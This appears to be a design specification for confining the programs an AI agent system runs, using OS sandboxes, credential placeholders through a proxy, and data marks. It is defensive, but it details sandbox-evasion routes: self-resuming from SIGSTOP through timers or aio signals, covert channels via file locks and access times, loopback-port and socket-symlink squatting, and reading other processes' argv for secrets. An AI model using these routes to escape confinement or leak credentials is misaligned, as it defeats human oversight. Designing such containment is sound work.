# security (spec): confinement and isolation

Status: design; the owner decisions of §13 are applied, those marked
"default, owner may change" as conservative defaults pending the owner.
Nothing below is built; no law named here exists.
Ids `C9`, `C11` are rewrites of `spec/security/SPEC.md`; `C15..C25` are
new and provisional. Research, sources and measurements:
`spec/security/CONFINEMENT-RESEARCH.md` (cited as R§n).

Every program an agent or a check runs is held by an operating-system
mechanism to its grants: the files it reads and writes, the hosts and
sockets it reaches, the processes it signals. Eukhe's own state is out of
reach of those programs. A decision core in Bend computes each program's
profile from its grants; Rust renders the profile into the mechanism of the
platform (Seatbelt on macOS; Landlock, seccomp and, where available, user
namespaces on Linux) and starts the program under it. A program the platform
cannot hold to its grants runs only under an explicit unconfined grant,
counted and reported. The label's "unconfined" qualifier is absent exactly
when every program of the run ran confined under a listed mechanism with no
disclosed, unfixed escape; "not isolated" is a separate qualifier (decisions
1 and 2 read df9's "confinement in force" that way, §13).

Philosophy rows covered: scope statement, ds10, df9, sr18, sr41, sr73,
sr91, sr98, sr119, sr136, sr161, sr172, sr179; record T11.

## 1. Words

- **program run**: one process image started through Eukhe's launcher, with
  every process it forks or execs: an external command of the `bash` tool,
  a Python kernel, an MCP stdio server, a language server, a check's
  command, a law check's proof run, a provider run, a credential run, an
  agent's file-tool run, an external tool run (below), and a model request
  to a provider that declares provider-side execution (sr73). A program run
  is live from its start until its last process exits. On Linux the
  launcher stays the program's parent as a child subreaper
  (`PR_SET_CHILD_SUBREAPER`), so every orphaned descendant is reparented to
  it; it knows when the last one exits and kills every one at a stop. On
  macOS no public interface follows a process's descendants once they are
  reparented, so the end of a program run there is not established. Each
  run's profile allows one per-run marker (`mach-lookup` of
  `eukhe.run.<id>`, a name no service registers), and `sandbox_check` (a
  libsystem interface outside the public SDK headers) serves only as a
  probe that can lower a claim: a process it reports sandboxed
  (`SANDBOX_FILTER_NONE`) with that marker allowed is taken as the run's,
  Eukhe kills every such process at a stop and when the launched process
  exits, and one found after that is recorded as a survivor. Confinement
  never rests on the probe: Seatbelt holds every descendant to the profile
  it inherits, found or not. So on macOS every program run counts as live,
  for disclosures (C15, C18) and marks, from its start until the
  principal's next re-establishment of isolation (C15), or until the
  principal states on the principal channel, recorded, that none of its
  processes survives. A run whose start would raise the mark of such a
  live program above the ceiling of a direct send, `AnyBind` or (macOS) a
  loopback bind its profile allows is refused, naming that statement
  (decision 15).
- **trusted base**: Eukhe's own processes (supervisor, workers, tiny
  workers: one binary, no plugins) and its launcher (df6). They are not
  program runs, and nothing else runs outside a profile with the user's
  access or acts on model output with it, except an `Unconfined` program
  run (§7; an in-process host tool call counts as one, C23). They create
  copies and snapshots only with `clonefile`,
  `FICLONE` or a plain copy; every copy, restore and hand-over they make
  resolves each path beneath its root without following a symlink
  (`openat2` with `RESOLVE_BENEATH | RESOLVE_NO_SYMLINKS` on Linux,
  `O_NOFOLLOW_ANY` on macOS), copies a symlink as a link, and refuses a
  path that leaves the root; a copy leaves out every state part in its
  source, and a restore or hand-over changes none (§4, copies). A restore
  or hand-over writes each changed or new file as a new file in the
  destination directory it opened and renames it over the target there,
  never in place, so no other name of the target's inode changes; before
  it writes, §4's listing of files with more than one link runs over its
  destination, and a name there that shares device and inode with a
  deny-set path is shown as that path (§8), one that shares them with a
  state file refused. Their own walks and comparisons over a path in the
  write reach of any program run on the account and machine (the state
  classification, §8's comparisons and walks) open each component without
  following a symlink (`openat2` with `RESOLVE_NO_SYMLINKS`,
  `O_NOFOLLOW_ANY`) and rule on the device and inode of what they opened
  (§4, aliases of state; §8). They carry out no read, write, edit or
  listing for an agent (that is the file-tool run's) and run no program
  but through the launcher. Every program run Eukhe starts on its own
  behalf (a provider run, a credential run, a file-tool run, an external
  tool run) is resolved once to an absolute real path through the clean
  `PATH`, the daemon's `PATH` with every write reach of a program run on
  the account and machine and every cache tree removed, and started with
  an environment that names none of them (`PATH`, `PYTHONPATH`,
  `NODE_PATH`, `GIT_*`, `LD_PRELOAD`, `DYLD_*` and the others on the
  release's list cleared or rewritten); it gets every credential and
  every prompt, tool result or other content of an agent's context on
  stdin or a pipe, never in argv or environment (C8, C9).
- **provider run**: a program run of a provider CLI that serves a model
  call. Its profile reads the CLI's install tree, its interpreter, the
  system paths of the base profile and the run's config dir (below);
  writes only that config dir and its private temp dir; sends only to
  the provider's hosts, through the proxy (C22) under a ceiling at least
  its mark; binds nothing; and reads nothing of the project, its copies or
  the state. The prompt arrives on stdin; a CLI that takes a prompt only in
  argv is refused. Its mark is at least the agent's context mark. Its
  reply returns to the agent's context, so whatever the run reads can
  leave in the reply, and the run holds no real token: the CLI's real
  config dir, and a Keychain item that holds its token, are credential
  state for every run, provider runs included (§4, credentials). The run
  gets a config dir of its own, in the work root, holding a copy of the
  CLI's configuration with each token replaced by a placeholder of the
  same form (for a JSON Web Token, an unsigned one carrying the real
  token's claims other than the signature), or the placeholder in the
  variable the release's per-CLI list names (`ANTHROPIC_API_KEY`,
  `CLAUDE_CODE_OAUTH_TOKEN`); each placeholder is fresh per run. Only on
  that provider run's own proxy connections (its port and proxy token,
  §5) to the provider's hosts the per-CLI list names does the proxy
  replace the placeholder by the real token in each
  request (its headers, a WebSocket upgrade request included, and the
  body of a token refresh request), and in a token endpoint's response
  replaces each new token by a new placeholder before the run sees it,
  storing the real one where the CLI keeps it; so the proxy reads the
  content of requests to those hosts (C22), through the CLI's base-URL
  setting pointed at a plain-HTTP endpoint of the run's proxy or a
  per-run certificate authority the CLI trusts. Which CLIs work this way
  is measured in R§5.4. A CLI that cannot work with a placeholder (it
  signs requests with the key, as AWS SigV4 does; it checks the token's
  signature itself; it reaches a token-bearing host by a path the proxy
  cannot read) gets the real token in its config dir, and each run report
  names it as holding the real token (§2, limits). Either way the CLI is
  used only with every built-in tool, hook, MCP server, plugin, file
  mention and command expansion in the prompt turned off (the release's
  per-CLI list), and only after a probe on the host finds that prompts
  asking for a canary file Eukhe placed in the run's config dir, through
  each of those features, return nothing of it; a CLI that fails the
  probe is reported unusable. The CLI's files are held as a credential
  run's (§4, provider runs): its install tree, its interpreter and that
  interpreter's load directories are state with no write, a CLI with any
  of them in a cache tree is refused, and one with any of them in the
  write reach of any program run on the account and machine runs only
  after the principal accepts their digests, bound and checked before
  each start. On macOS a CLI that holds the real token and keeps it in
  the Keychain gets `mach-lookup` of the security daemon (securityd) in
  its profile, a stated exposure: the run can read every Keychain item
  that CLI's signing identity can read (§11). Login to the CLI (OAuth
  with a loopback listener) is
  done by the principal outside Eukhe. A CLI that fails under its
  profile is reported unusable, and the daemon reaches the provider
  through its HTTP API instead (§11). Where the platform cannot enforce
  the profile, the provider run is `Unconfined` or refused as §7 states
  for provider, credential and file-tool runs.
- **credential run**: a program run of a credential helper, a command the
  principal configures to obtain a credential (an AWS
  `credential_process`, an API key helper). Its profile reads the files
  the principal names for it and its own files (§4, credential runs),
  connects only to the agent sockets the principal names, sends only to
  the vault hosts the principal names, and writes nothing but its private
  temp dir; it returns the value to the daemon on a pipe. Planted code
  inside a credential run sees the credential, so its files stay bound
  by digest (§4, credential runs): a script helper is started through its
  interpreter with that interpreter's isolation flags (Python `-I`, which
  drops the user site directory and its `.pth` files), and the release
  lists each interpreter's own load directories (Python's user site,
  `~/.node_modules` and the like). A helper that opens a GUI or talks to
  a desktop agent works only through an agent socket the principal names;
  one with no such socket (some biometric prompts) is refused or run by
  the principal (§11). Where the platform cannot enforce its profile (on
  Linux below Landlock ABI 9, a helper that needs an agent socket), the
  credential run is `Unconfined` or refused as §7 states. A credential
  run can put what it reads (a
  vault token, a source key) in the argv or environment of its own
  children. So on macOS and on Linux without a PID namespace, where a
  confined program reads the argv (and on macOS the environment) of the
  user's other processes, a credential run starts only while every other
  live confined program on the account and machine is paused, as for the
  TUI's user shell (§8): on Linux through the cgroup v2 freezer
  (`cgroup.freeze`) of the run's own leaf cgroup, which the launcher
  creates in a subtree delegated to Eukhe (a systemd user scope with
  `Delegate=yes` where the session's own cgroup is not delegated) and
  which no write tree reaches (§4, Eukhe's process control files); a
  frozen task does not run whatever signal it receives. `SIGSTOP` does
  not hold a Linux program: a POSIX timer it armed before (`timer_create`
  with `SIGEV_SIGNAL` and `SIGCONT`) resumes it within one interval, and
  seccomp cannot inspect that argument. So where the host gives Eukhe no
  freezer, the pause ends every process of each such run through the
  subreaper instead (a long-lived program restarts afterwards), recorded
  and shown on the run's principal channel. `SIGSTOP` does not hold a
  macOS program either: another process of its run can send it `SIGCONT`
  (`(allow signal (target same-sandbox))`), and so can the kernel on the
  program's own behalf, when an asynchronous read it queued before
  (`aio_read` or `lio_listio` with `SIGEV_SIGNAL` and `SIGCONT`)
  completes, which no Seatbelt rule filters (measured under a
  deny-default profile, R§5.1). So on macOS the pause is kept only for a
  credential run and an `Unconfined` step, which are rare and announced
  in their notice: there it ends every process the probe takes as some
  run's (a long-lived program restarts afterwards), recorded and shown
  on each run's principal channel, and the event starts only after the
  probe finds none of them left. At a TUI command, a restore or a
  hand-over macOS programs keep running (decision 18; §2, limits). No other
  program run starts until the credential run ends, and the paused runs
  resume only when every process of the credential run has exited and
  been reaped; Eukhe kills any process it leaves running first, so a
  helper that needs a lasting process uses one the principal started (an
  agent whose socket is credential state, §4). On Linux the launcher holds
  the credential run as a child subreaper, so it finds every descendant.
  On macOS the probe finds its descendants by its run's marker; there the
  pause and the finding of those descendants both rest on the probe, so
  the report of each run live at a credential-run start on macOS states
  that the credential run's inputs were exposed to a process the probe
  missed. The pause lasts the credential run's whole life and is shown on
  the principal channel of each paused run. Tier N needs no pause: each
  run has its own PID namespace and `/proc`.
- **file-tool run**: one long-lived program run per agent, of Eukhe's own
  file-tool executable, under the read and write grants of that agent's
  programs (no network, socket, bind or cache grant, C21), which
  carries out every read, write, edit and listing of the agent's file
  tools; the daemon hands it each request on a pipe. It is restarted on a
  grant change, and on a rise of the agent's context mark above its own,
  since a live program refuses an input above its mark (C7, C21); a
  restart is a run start. Its writes are a program run's writes: they
  take its mark (below), meet the deny set and name rules of its profile
  (§5, §8), and are found by the end-of-run walk and §8's walks like any
  other run's. Opens through symlinks, on `/proc`, `/sys`, `devfs` or
  `fdesc`, and of FIFOs, sockets and devices are decided by its profile as
  for any program. Where the platform cannot enforce its profile, the
  file-tool run is `Unconfined` or refused as §7 states; the agent keeps
  its file tools unless the run is refused.
- **external tool run**: a program run of a tool the daemon itself needs
  (`git` for the held-out search of §4, and the others on the release's
  list), resolved and started as the trusted base starts every run on its
  own behalf (above), under a profile that writes at most the tree it
  acts on and reaches no state, so no deferred execution file and no
  binary a program wrote runs with the trusted base's access.
- **grant** (program grants, a subset of the capability vocabulary of
  `SPEC.md` §1):
  - `Read{tree}`, `Write{tree}`: a real path tree. A readable file is
    executable: an interpreter or the dynamic loader runs any file it can
    read, so no separate execute grant exists.
  - `Send{host, ceiling}`: TCP to one exact host name through Eukhe's proxy,
    carrying data up to `ceiling`. `SendAny{ceiling}`: every host.
  - `Socket{path}`: connect to one pathname Unix socket.
  - `Serve{Loopback, ceiling}`: accept connections from the same machine,
    whose other programs and users (a browser a web page drives included)
    reach it, carrying data up to `ceiling`. A program under it can bind a
    loopback port one of the principal's own services uses while that
    service is stopped, and answer the principal's clients in its place
    (a `psql` that sends its password); only the ports of Eukhe, the
    trusted base and software delegates are kept from it (§4).
    `Serve{Any, ceiling}`: from any host, carrying data up to `ceiling`.
    any host, carrying data up to `ceiling`.
  - `Unconfined`: start the program with no mechanism; counted under tm8.
    A grant to run check code unconfined binds to the judged work state's
    digest (sr112).
- **state**: what df9 isolates, as paths, sockets and processes on the
  machine (table in §4).
- **mark of a program run**: the highest of the agent's context label (its
  argv, environment and stdin carry the context) and the marks of the paths
  its profile reads; an `Unconfined` run has the highest mark (its output
  carries the highest mark). A run's write reach is its write trees, or,
  for an `Unconfined` run, every path the user can write. Every path in a
  run's write reach takes the run's mark from the run's start (C6), so a
  later run that reads it counts it. When a run starts, and whenever a live
  program's mark rises, every live program whose read trees overlap that
  write reach takes the mark if higher, and its own write reach takes the
  raised mark in turn, to a fixed point. A program whose mark rises is held
  to it: the proxy decides its later sends at the raised mark and closes
  each connection it holds open for it to a host whose ceiling is below
  that mark, before the run that raised it starts (C22), and
  one whose profile allows a direct send, `AnyBind` or, on macOS (where
  every program and user shares loopback), a loopback bind with a ceiling below
  it, or holds the cache grant and rises above the default mark, is stopped
  before the run that raised it starts (C21). A live program refuses an
  input above its current mark (C7). Path marks are kept per account and
  machine with the store and read by every run's core, so a mark set in
  one session binds the next, and every copy, snapshot, restore and
  hand-over the trusted base makes gives each destination path at least
  its source path's mark (§4); only the principal lowers a path's mark, on
  the principal channel, recorded, and the highest mark an `Unconfined`
  run gives every path the user can write is lowered only by the
  principal's explicit re-establishment of isolation (C15, decision 13).
  Apart from those copies, snapshots, restores and hand-overs, every write
  is a program run's write (an agent's file tools write through its
  file-tool run), so every written path takes its writer's mark by the
  rules above.
  A regular file in an in-place write tree that has more than one link at
  the run's start (a pnpm store or a local `git clone` shares inodes
  across projects) changes under every one of its names when written in
  place, since Seatbelt and Landlock decide a write by the name it opens
  (measured on Seatbelt, R§5.1), so the marks of such files are kept by
  device and inode as well as by path, and every name of the file carries
  the mark its write reach gives (§4, aliases).
  Channels between runs that no path rule
  covers count as trees every program that reaches them both reads and
  writes: on Linux without a PID namespace, the argv of live programs
  (`/proc/<pid>/cmdline`), which every live program reaches; on macOS, the
  argv and environment of every live process of the user not hardened
  against it (`kern.procargs2`, which no Seatbelt rule filters, R§5.1),
  which every live program reaches; the POSIX
  shared memory and semaphore namespace (`/dev/shm` on Linux, the
  `ipc-posix-*` names on macOS) of every profile that allows it; each
  agent socket of a `Socket` grant, whose agent keeps what a caller stores
  (gpg-agent's `PUTVAL`, an ssh key's comment) for later callers, with a
  per-account mark that persists while the agent lives; and, on macOS
  and Landlock tiers, the loopback servers of live programs (TCP, and UDP
  under `Serve{Any, c}`), which every program of a run with a direct
  `AnyNet` reaches. So the marks of
  programs that share such a channel join. SysV IPC and
  POSIX message queues are denied wherever no IPC namespace separates runs
  (§5). The base profile's shared writes (the temp dir; the POSIX shared
  memory and semaphore namespace, where an interactive program reaches
  every object of the user's processes; on macOS the per-user temp
  directory that Xcode tool shims need) are
  write trees like any other, for marks and for C17's and tm8's counts;
  check and unattended profiles have none of them (C20, C24). On macOS the
  per-user cache directory (`$DARWIN_USER_CACHE_DIR`), whose clang and
  Swift module caches later builds load as code, is on the release's
  cache list: only the cache grant writes it, and every confined
  environment sets `CLANG_MODULE_CACHE_PATH` to a directory in its run's
  private temp dir. The read
  trees in `widened` (§5: a descriptor changes a file's mode, group or
  times there) are in the run's write reach too; on Landlock tiers that
  puts the base read set in every run's write reach, so marks there join
  across runs that read it.
- **profile**: what the mechanism allows one program run: read trees, write
  trees; network (`NoNet`, `Proxy{hosts}`, `AnyNet`); Unix socket paths;
  bind (`NoBind`, `Loopback`, `AnyBind`); signals, tracing, limits and
  scheduling limited to the run's own processes.
- **mechanism**: one of the kinds of sr161 with its version: Seatbelt on a
  macOS build; Landlock at an ABI with a seccomp filter on a kernel
  release; user, mount, network and PID namespaces with a seccomp filter; a
  provider sandbox with an attestation on the trusted base list; a proof
  under a listed closure (df10). The version of the first three includes
  the Eukhe build whose launcher and renderer apply them. **listed**: on
  the release's escape list (§9) with its escape classes.
- **escape list in force** at a position: the release's list plus every
  disclosure ingested on the account before that position; a run records
  those ingested before its start at its start, and one ingested during it
  at ingestion.
- **platform facts**: what the host reports before each program run: OS and
  build or kernel release, Landlock ABI, whether user namespaces can be
  created, whether a Seatbelt profile can be applied (it cannot inside an
  already sandboxed process, R§1.2).
- **outcome** of a program run: `Confined{profile, mechanism}`,
  `Unconfined{cause}` or `Refused{grant needed or cause}` (a cause: a held
  check's exclusive window, C20; a mark the start would raise past a live
  macOS program's ceiling, §1).
- **deferred execution file**: a file that software outside Eukhe runs
  later without asking (`.git/hooks/*`, `.git/config`, shell start-up
  files, `.envrc`; the list ships per release). Writes to those of §8's
  deny set are denied on macOS and in tier N (decision 10); elsewhere
  writing one inside a write grant is within the grant, listed in the
  report (§8), and its later run is the principal's program run, outside
  Eukhe.
- **cache grant**: the shipped write grant on the package cache trees of
  the default tools (§11; decision 5), held only by interactive program
  runs that are not long-lived (C21) and whose mark is at most the
  contract's default mark; a run above it, a long-lived program, and every
  program run of a scheduled, loop or autoresearch run, reads the
  caches only.

## 2. Requirements

### Threat model

The adversary is every program an agent or a check runs, under the
principal's OS user, with this design known to it. A program run that ends
`Confined` under a listed mechanism version with no disclosed, unfixed
escape on the escape list in force (C19) gets the guarantees below, within
the narrowings and widenings §5 names. G2 and G5 cover Eukhe's state only
while the run is isolated (C15); the report says from which position it is
not.

|Id|Guarantee|Requirements|
|---|---|---|
|G1|Writes stay in scope. A program creates, changes, removes, renames or links nothing outside its write grants and its private temp dir, and changes no mode, owner, times, extended attributes or inode flags outside them, except the metadata changes §5 names as widened, the base profile's shared writes (§1), and the content of a file in an in-place write tree that has other hard links, which changes under every one of its names (listed before the run, §4; a copy Eukhe makes has no such file), each counted and reported; a check or unattended program changes nothing outside its copy and its private temp dir. When any program crashes or is denied an access, check and unattended ones included, the operating system writes a record outside every profile with data the program chose (macOS ReportCrash, and the unified log's Sandbox line naming the denied path or service; a Linux `core_pattern` helper such as systemd-coredump, which runs whatever `RLIMIT_CORE` is; the Linux kernel's message for an uncaught fatal signal and Landlock's audit records, in the kernel log, the journal and `/var/log`), into stores no agent program reads (C20, §4 crash reports and system logs); the report states this. It signals, traces, or changes the limits or scheduling of no process outside its run, except on tier L3, which is reported not isolated.|C9, C11, C20, C24|
|G2|Listed secrets stay unread. No program reads the content of a state part (§4: the store, credentials, held-out content, check tools and closure parts) or receives it through the argv or environment of Eukhe's processes or the program runs it starts on its own behalf (§1), a socket, a shared memory object, a crash report or a system log. The principal's own processes are out of reach only where unprivileged user namespaces exist (tier N: each confined program has its own PID namespace and `/proc`); on macOS and on Linux tiers without user namespaces a confined program reads their argv (and on macOS their environment), which Eukhe detects by a scan and does not prevent (limits below). On Landlock tiers without a mount namespace the metadata and entry names of state stay readable, never content (C9).|C9, C11, C20|
|G3|Network stays within the grant. A program reaches only the hosts, Unix sockets and binds its grants name, and sends only under a ceiling at least its mark, where the mark follows data through paths and the channels §1 lists. Every write but Eukhe's own copies, snapshots, restores and hand-overs (which carry their source's mark, §1) is a program run's write, an agent's file tools included (§1, file-tool run), so every written path takes its writer's mark.|C9, C21, C22|
|G4|Nothing persists into later runs unseen, for the listed locations only: the release's deferred-execution list (versioned, named in each run's report as "deferred-execution list vN") and auto-start list, resolved as §4 and §8 state. No program writes an auto-start location, Eukhe's executables or launcher, or a software delegate; a deferred execution file it writes is denied (macOS, tier N) or listed and shown on the principal channel before the principal's next command from the TUI (§8); the cache trees it writes under the cache grant are reported (decision 5).|C9, C11, C17|
|G5|Nothing impersonates Eukhe's tools. No program takes the place of a socket, abstract name, loopback port or executable that Eukhe or a software delegate reaches (an executable Eukhe resolves for a program run on its own behalf included, §1), and no program output acts as control input on a principal channel endpoint; a new file it writes in a directory on the principal's `PATH` is denied (macOS) or listed and shown (§8). The principal's own services are not covered (limits below).|C9, C11|
|G6|Claims hold. The record, report and label claim no more than holds: each qualifier is set exactly as C18 states, and the report states each limit below that applies to the run.|C17, C18|

Limits. The design does not give the following; each is stated, not
closed:

- Covert and side channels between processes of the same user. Two
  cooperating programs can pass data through shared state that carries no
  file, socket, shared memory or argument content: file locks, access
  times, the metadata and entry names readable on Landlock tiers,
  file-change notifications, abstract socket names and bound ports,
  process lists, resource use and timing. Marks do not follow data through
  them, so a program at a high mark can pass data to a live or later
  program at a lower mark, which sends it within its own ceiling, and a
  held-out check's code can pass held-out content to a worker's program.
  Eukhe measures them (C25) and states them in the report. It narrows some
  (a held-out check runs alone, C20; no macOS profile reaches FSEvents;
  tier N binds set no access time) and closes none.
- Kernel and hardware isolation. A kernel bug reachable from an allowed
  call, a hardware side channel (cache timing, transient execution,
  Rowhammer) and resource exhaustion (memory, disk, process count; limits
  are measured, never guaranteed, §5) lie outside the guarantees. A
  disclosed escape voids confinement through the escape list (C19);
  undisclosed ones are measured (C25). Tier N adds PID, IPC, network and
  mount namespaces, which separate processes, IPC objects, loopback and
  the file view of each run; no tier separates the kernel or the hardware.
- Files outside the lists. A file that some tool runs later with the
  user's access but that is on neither the deferred-execution list nor
  the auto-start list (an editor's task file that runs on folder open, a
  tool configuration that names a command) is not covered by G4; the
  release adds entries as they are found.
- Exposures stated where they arise: an interactive `Unconfined` step
  reaches whatever the user can (§7, decision 14); on macOS a program
  run's end is not established (§1, decision 15), so the pause of
  the other confined programs while a credential run runs rests on the
  probe (§1); an ssh-agent
  confirm prompt shows a caller-chosen comment (§11); a command the
  principal runs in another terminal gets no notice of deferred execution
  files, and a git directory it creates in a live program's write tree
  is unwatched until Eukhe's watch reports it (§8); a directory that only shells which never started an Eukhe
  client put on `PATH` is outside the principal's `PATH` (§8); copies of
  held-out content are searched for in the scope and its copies only
  (§4).
- Tokens held by a program's own code. A provider run gets a placeholder
  and an MCP server for an HTTP API gets none; the proxy adds the real
  token (§1, §4), so
  G2 covers their tokens in full. A CLI or server that cannot work with a
  placeholder (it signs requests with the key, checks the token's
  signature itself, or speaks a protocol the proxy cannot rewrite) holds
  the real token, and its reply or tool results return to the agent's
  context: G2 holds for that token only as far as its bound code (§1, §4)
  returns none of it and, on macOS and on Linux without a PID namespace,
  where a confined program reads the argv (and on macOS the environment)
  of every other process of the user (C9), puts none of it in the argv
  or environment of a process it starts (a database server's `psql`
  child with `PGPASSWORD`, a `git clone` with the token in its URL). Such
  a server is long-lived, so no pause guards it as one guards a
  credential run (§1), and the §4 scan sees only a child live at a scan.
  Each run report names every such CLI and server and, on those
  platforms, states this exposure. For a CLI the per-CLI list turns off
  each feature known to read
  a local file for the model, and the host probe of §1 tests those
  features only. On macOS such a CLI whose token is in the Keychain can
  read every Keychain item its signing identity can read (§1, §11), and
  the same holds for those items.
- macOS programs during TUI commands, restores and hand-overs (decision
  18). A pause does not hold a macOS program (it resumes itself through
  an asynchronous read's completion signal, R§5.1), and ending every
  live program at each of these events would break the principal's
  work, so live programs keep running through them. In that window a
  confined program can read the argv and environment of the principal's
  short-lived processes the command starts (`kern.procargs2`), which the
  §4 scan detects and does not prevent, and can write into a git or
  `PATH` directory the command creates in its write tree before the walk
  at the command's end lists it and ends the run (§8): a hook it writes
  there can run during the command itself (a `post-checkout` during a
  `git clone`). Each run report on macOS states this window for each TUI
  command, restore and hand-over during which a program run was live.
- Copies made during a loss. An `Unconfined` program run can copy state
  content (credentials, held-out content, the store) into files the user
  can write. Re-establishment does not find those copies, and it lowers
  their marks (decision 13), so after it G2 and G3 do not cover them.
  Re-establishment marks every credential Eukhe held during the loss as
  exposed. Eukhe keeps using it; the label and report of every run say
  "credentials exposed since <time> (unconfined step); rotate them", a
  notice on the principal channel says so once per session, and the mark
  clears when the principal states the rotation, recorded, or the
  credential's value changes. Held-out content that existed during the
  loss is no longer held out until the principal replaces it (C15).
- The principal's own services. A program under a `Serve` grant can bind
  a loopback port a service of the principal uses while it is stopped
  (§1). On Linux without a network namespace a program can bind any free
  abstract Unix name, with no grant, and answer the principal's tools
  that connect to it (an X server's `@/tmp/.X11-unix/X<n>` while that
  display is down). A program that listens on a socket in its private
  temp dir can also put a symlink to it at a socket name of the
  principal's in its write tree, free or removed by the program (a
  development database's `.s.PGSQL.5432`, an editor's IPC socket), and
  the principal's clients follow it; listening there needs a `Serve`
  grant on macOS and on Landlock tiers (§5), and in tier N the private
  temp dir lies in the run's own mount namespace, where a host symlink
  points at nothing. The sockets of tools that hand the principal's
  terminal to whatever answers are state (§4, principal channel
  endpoints).
  Landlock's abstract scope (ABI 6, Linux 6.12 and
  later, used on tiers L1 and L2) covers connect and send: a confined
  program reaches no abstract socket bound outside its own domain. It
  does not cover bind, so it does not stop the squatting. In tier N each
  run has its own network namespace, whose abstract names and loopback
  nobody outside the run reaches, so neither case arises there. The
  report states this exposure for every run with a `Serve` grant or on a
  Landlock tier without a network namespace (C17). A service of the
  principal that binds a specific address at a proxy port with
  `SO_REUSEADDR` receives what a macOS program sends to that port (§5).
- The principal's own processes. On macOS (`kern.procargs2`: argv and
  environment) and on Linux tiers without user namespaces (L1 to L3:
  `/proc/<pid>/cmdline`, argv only, since `environ` needs the ptrace
  access Landlock scopes) every confined program reads the principal's
  processes, a shell that exports a provider key or a `curl -H` command
  line among them. Where unprivileged user namespaces exist (tier N) each
  confined program runs in its own PID namespace with its own `/proc`,
  and they are out of reach. Eukhe detects a value of a credential it
  uses there by a scan (§4); the scan does not prevent the read, and a
  value that appears and disappears between two scans goes undetected.
  The report states this split for every run on those platforms.

Known covert channels, with the evidence for each (R§7):

|Channel|Where|Evidence|
|---|---|---|
|file locks (`flock`, `fcntl`) on a descriptor opened for reading|every platform|measured on macOS 27.3: under `(deny default)` with only `file-read*`, `LOCK_EX` on a read-only descriptor made an outside `LOCK_NB` attempt fail with `EWOULDBLOCK`; Landlock does not cover `flock` (R§2.1)|
|access times|file systems that keep them|measured: on Linux 6.18 a read set a two-day-old access time on a `relatime` tmpfs and left it unchanged on a `noatime` btrfs mount; on macOS 27.3 APFS a read left it unchanged|
|metadata and entry names|Landlock tiers without a mount namespace|documented: Landlock restricts no `stat`, `chdir` or `access` (R§2.1)|
|inotify and fanotify events|Linux, tier N binds included|reported in review: watches follow inodes, so events cross binds (R§7); not measured|
|FSEvents paths|macOS|reported, unconfirmed (R§5.1); no profile reaches FSEvents|
|abstract socket names, bound ports|Linux without a network namespace|measured on Linux 6.18: `/proc/net/unix` and `/proc/net/tcp` are mode 0444, and the former listed 23 abstract names|
|process lists, resource use, timing|every platform|not measured (C25)|

### Requirements

|Id|Requirement|Rows|
|---|---|---|
|C9|A program holds its grants. Every program run is started under a listed mechanism with the profile the core computed from the run's grants: it reads and writes a real path (content, directory entries, and mode, owner, times, extended attributes and inode flags) only when a grant covers the access and §4 does not forbid that access for a state part the path lies in (each part has its own forbidden set: no access at all to the store and to credentials, no write to `/proc` and Eukhe's executables), and every such access except those §5 names as narrowed; beyond its grants it changes only the mode, group and times §5 names as widened, never of a state part or a directory on a path to one, and a check or unattended program run changes none (C20, C24); an interactive program also reads and writes every POSIX shared memory and semaphore object of the user's processes, a shared write counted under tm8 and reported (§1), and Eukhe's processes and delegates hold no such object. Provider runs, credential runs, file-tool runs and external tool runs are program runs under this rule, with the profiles §1 gives them; a provider, credential or file-tool run runs `Unconfined` only where the platform cannot enforce its profile and the run holds `Unconfined` (§7, decision 17), and an external tool run never does. On Landlock tiers without a mount namespace the existence, size, times, mode and inode flags of every path, and through file notifications the entry names in every directory, state included, stay readable without a grant, never content; extended attributes can hold content, so there every form of reading or writing them is refused, and inode flags are never set (§5). On macOS no profile reaches FSEvents, whose daemon reports changes by path whatever a subscriber's sandbox allows (§5); a confined program there can read the argv and environment of every process of the user not hardened against it (`kern.procargs2`, measured, R§5.1), and on Linux without a PID namespace their argv (`/proc/<pid>/cmdline`; `environ` needs the ptrace access Landlock scopes), so neither Eukhe's processes nor any program run Eukhe starts on its own behalf (§1: provider, credential, file-tool and external tool runs) carries a credential, or a prompt, tool result or other content of an agent's context, in argv or environment (C8; such a run gets it on stdin or a pipe, and a provider CLI that takes a prompt only in argv is refused), a credential run, whose children can carry what it reads, runs only while every other confined program is paused (§1), and the report states that the principal's other processes are exposed this way. A secret Eukhe's settings hold for a program run (an MCP server's `env` or `args` value, a credential of §4) never enters the program when it serves an HTTP API: the proxy adds it as the `Authorization` header of the requests to the granted host (§4, credentials). Only a server that needs the raw token receives it, never in argv, and on macOS never in its environment: it reaches the program through a file in the run's private temp dir, which no other run reaches, named in the variable the release's per-server list or the principal gives; on macOS a server that takes it only from its environment starts only when the principal allows that for the server, recorded, and the §4 scan then finds the value and places a loss (C15). That metadata and the other covert channels of §2's limits (file locks on every platform, file-change notifications, abstract socket names and bound ports on Linux without a network namespace, timing) are channels between runs that §1's marks do not count; they are measured (C25) and stated in the report. It reaches a host only under a `Send` or `SendAny` grant whose ceiling is at least the run's mark, through Eukhe's proxy wherever the platform can force it (§5), and directly only under `SendAny` with sr54's admission; it accepts connections from other hosts only under `Serve{Any, c}`, and from this machine only under `Serve{Loopback, c}` (TCP only) or `Serve{Any, c}`, with `c` at least that mark (on Landlock tiers `listen` is denied without `Serve{Any, c}`, since a `listen` on an unbound socket binds without Landlock's bind check), and binds no port of an endpoint the trusted base or a software delegate uses on this machine, at any of its addresses (§4: Eukhe's services, local model providers and gateways, MCP servers over HTTP, delegates, Eukhe's own login listeners); it creates a pathname socket only in its run's private temp dir, no entry of that dir (a socket, or a directory holding one or a `.git` entry) appears outside it by rename or link, no socket it made appears outside it by bind, and it connects to one there (§5); it connects to any other Unix socket only under a `Socket` grant naming a path on the release's list of agent sockets: services that open no file or device, start no program and load no code their caller names, and return to their caller nothing a user types (an ssh-agent only when a probe shows it refuses to load a provider library the caller names through `ssh-add -s`; a gpg-agent only through its restricted extra socket, `S.gpg-agent.extra`, when a probe shows that it refuses `GET_PASSPHRASE` and `PRESET_PASSPHRASE` there and ignores a caller's `OPTION ttyname`, `display` and `putenv`), and, the credential run that uses it aside, never to an agent a credential run uses (§4, credentials), since an agent signs and decrypts for any caller (the extra socket answers `PKDECRYPT`, which is what it exists to forward), any other socket (a container engine, the Nix daemon) needing `Unconfined`; it signals, traces, and changes the limits or scheduling of only processes of its own run (on Linux without a PID namespace it can read other processes' `cmdline` and `status`, §4, and a credential run runs only while every other confined program is paused, §1), except on tier L3, where the mechanism cannot scope signals: there it can signal every process of the user, a platform fact that is reported and places a loss (C15, decision 2). When the platform cannot enforce a part of the profile, the run is started only under `Unconfined` and 